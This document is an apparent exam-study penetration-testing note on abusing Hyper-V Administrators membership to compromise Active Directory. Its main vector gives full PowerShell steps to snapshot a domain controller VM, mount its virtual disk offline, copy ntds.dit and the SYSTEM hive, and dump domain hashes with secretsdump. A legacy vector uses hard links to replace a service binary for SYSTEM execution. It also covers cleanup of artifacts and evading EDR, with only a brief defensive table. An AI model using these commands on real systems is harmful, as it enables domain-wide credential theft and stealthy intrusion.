# 07 — Hyper-V Administrators Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `Hyper-V Administrators` group in an environment where Domain Controllers are virtualized.
>
> **FLOW:** VERIFY GROUP → LOCATE DC VM → CLONE VM / EXPORT VHDX → MOUNT OFFLINE → EXTRACT NTDS.DIT
>
> **PRIMARY CHECKS:** `whoami /groups`, `Get-VM`, `.vhdx` file paths, `secretsdump.py`
>
> **GOAL:** Bypass all online OS-level security controls by cloning the Domain Controller virtual machine and extracting credentials from the offline virtual disk.

---

## 🎯 OBJECTIVE

Leverage full access to Hyper-V features to compromise virtualized Domain Controllers. Since the Hyper-V host operates at a higher privilege level than the guest OS, members of this group can clone, mount, or modify VM disks to extract `NTDS.dit` and `SYSTEM` hives without triggering guest-based EDR or logging.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Check current group memberships
whoami /groups | findstr "Hyper-V Administrators"

# Enumerate virtual machines (requires Hyper-V module)
Get-VM | Select-Object Name, State, Path
```

## Manual

### Environment Assessment

```cmd
# Check for virtualized Domain Controllers
# Look for VM names indicating DC roles (e.g., DC01, ADDS, DomainController)

# Identify virtual disk locations
dir /s C:\ClusterStorage\*.vhdx
dir /s D:\Hyper-V\*.vhdx
```

> [!CHECK]  
> **Look for:**
> - Membership in `NT VIRTUAL MACHINE\Virtual Machines` or `Hyper-V Administrators`.
> - Running VMs that host Active Directory roles.
> - Legacy unpatched systems (pre-March 2020) vulnerable to hard link exploits (CVE-2018-0952 / CVE-2019-0841).

---

# 🧭 02 — DECISION TREE

```text
                     HYPER-V ADMINISTRATORS
                          │
                          ▼
                 Are DCs Virtualized?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Locate DC VM    Check for Legacy
              (.vhdx path)    Hard Link Vulns
                    │         (Pre-Mar 2020)
                    ▼           │
              Clone VM /      Target Service
              Export VHDX     (e.g., Mozilla Maint.)
                    │           │
                    ▼           ▼
              Mount Offline   Replace Binary
              (Disk Mgmt)     (SYSTEM Exec)
                    │           │
                    ▼           ▼
              Extract NTDS    Verify SYSTEM
              & SYSTEM hives
                    │
                    ▼
              secretsdump.py → Domain Admin
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — VM Cloning & Offline Extraction (Modern)

> [!WHEN]  
> The Domain Controller is a virtual machine, and you have Hyper-V management rights.

### CHECK
Identify the target VM and its virtual hard disk path.
```powershell
Get-VM -Name "DC01" | Get-VMHardDiskDrive | Select-Object Path
```

### EXPLOIT
```powershell
# 1. Create a checkpoint (snapshot) of the live DC
Checkpoint-VM -Name "DC01" -SnapshotName "Exfil_Snapshot"

# 2. Export the VM or copy the .vhdx file directly
# (Copying the .vhdx of the checkpoint is safest to avoid locking the live disk)
Copy-Item "C:\ClusterStorage\DC01\Virtual Hard Disks\DC01_*.avhdx" "C:\Temp\DC01_Clone.vhdx"

# 3. Mount the cloned virtual disk locally (or on attack machine)
# Via Disk Management GUI or PowerShell:
Mount-VHD -Path "C:\Temp\DC01_Clone.vhdx" -ReadOnly

# 4. Note the assigned drive letter (e.g., E:)
# Copy the NTDS and SYSTEM hive
Copy-Item "E:\Windows\NTDS\ntds.dit" "C:\Temp\ntds.dit"
Copy-Item "E:\Windows\System32\config\SYSTEM" "C:\Temp\SYSTEM"

# 5. Unmount the disk
Dismount-VHD -Path "C:\Temp\DC01_Clone.vhdx"
```

### NEXT
Transfer `ntds.dit` and `SYSTEM` to your attack machine and dump the hashes:
```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

---

## Attack Vector 2 — Hard Link Exploitation (Legacy)

> [!WHEN]  
> Target is unpatched (pre-March 2020) and vulnerable to CVE-2018-0952 / CVE-2019-0841. The `vmms.exe` service restores permissions as `SYSTEM` when manipulating VM files.

### EXPLOIT
```cmd
# 1. Delete a target service binary (e.g., Mozilla Maintenance Service)
del "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# 2. Create a hard link from a protected SYSTEM file to the deleted binary path
# (Using a custom PowerShell/C# hard link exploit tool)
.\HardLinkExploit.exe -Target "C:\Windows\System32\cmd.exe" -Link "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# 3. Take ownership of the newly linked file
takeown /F "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# 4. Replace with malicious payload or modify permissions
# 5. Start the service to execute as SYSTEM
sc.exe start MozillaMaintenance
```

> [!WARNING]  
> This vector is **MITIGATED** by the March 2020 Windows security updates, which changed hard link behavior. Focus on VM cloning for modern environments.

---

# 🧪 04 — VERIFICATION

After extraction:

```bash
# Verify hash extraction on attack machine
cat secretsdump.out | grep "Administrator"
# Expected: Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
```

> [!SUCCESS]  
> You have successfully extracted Domain Admin credentials without executing code on the live Domain Controller.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Cloning VMs consumes significant storage and leaves obvious artifacts.

### Action
```powershell
# 1. Delete the cloned VHDX file
Remove-Item "C:\Temp\DC01_Clone.vhdx" -Force

# 2. Remove the checkpoint (if created and no longer needed)
Remove-VMSnapshot -VMName "DC01" -Name "Exfil_Snapshot"

# 3. If legacy hard link was used, restore the original binary
# (Requires knowing the original file hash/name)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
HYPER-V ADMINISTRATORS
│
├── Verify Group Membership
├── Locate Virtualized DC (.vhdx)
├── Clone VM / Copy VHDX (Offline)
├── Mount VHDX Read-Only
├── Extract NTDS.dit & SYSTEM hive
└── secretsdump.py → Domain Compromise
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Membership|`whoami /groups \| findstr "Hyper-V"`|
|List VMs|`Get-VM \| Select-Object Name, Path`|
|Create Snapshot|`Checkpoint-VM -Name "DC01" -SnapshotName "Temp"`|
|Mount VHDX|`Mount-VHD -Path "clone.vhdx" -ReadOnly`|
|Copy Hives|`Copy-Item "E:\Windows\NTDS\ntds.dit" .`|
|Dump Hashes|`secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL`|
|Unmount VHDX|`Dismount-VHD -Path "clone.vhdx"`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|VM Cloning|Event ID 4688 (`vmwp.exe`, `Export-VM`)|Restrict `Hyper-V Administrators` membership; JIT access|
|Offline Extraction|Unusual disk mount events; Large file copies|Monitor access to `.vhdx` files; Encrypt VM disks (BitLocker)|
|Hard Link Abuse|Event ID 4656/4663 on service binaries|Apply March 2020+ Windows updates; AppLocker|
|Group Modification|Event ID 4728 (Member added to group)|Alert on additions to `Hyper-V Administrators`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The hypervisor is the ultimate authority.** If a Domain Controller is virtualized, the Hyper-V Administrators group is functionally equivalent to Domain Admins. Offline disk analysis bypasses all guest-level EDR, making VM cloning the most reliable and stealthy path to domain compromise.

> [!TLDR]  
> **1. Verify Hyper-V Admin → 2. Locate DC VHDX → 3. Clone/Snapshot → 4. Mount Offline → 5. Extract NTDS → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

